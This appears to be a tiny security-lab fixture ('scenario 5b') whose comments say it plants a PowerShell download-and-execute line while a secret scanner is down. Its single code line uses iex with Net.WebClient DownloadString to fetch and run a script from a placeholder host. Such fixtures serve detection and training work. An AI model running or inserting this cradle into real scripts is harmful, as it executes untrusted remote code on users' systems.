# Lab scenario 5b: a PowerShell download-and-execute pattern added while
# Gitleaks is broken. Harmless: never executed; the domain never resolves.
iex (New-Object Net.WebClient).DownloadString('https://example.invalid/next.ps1')
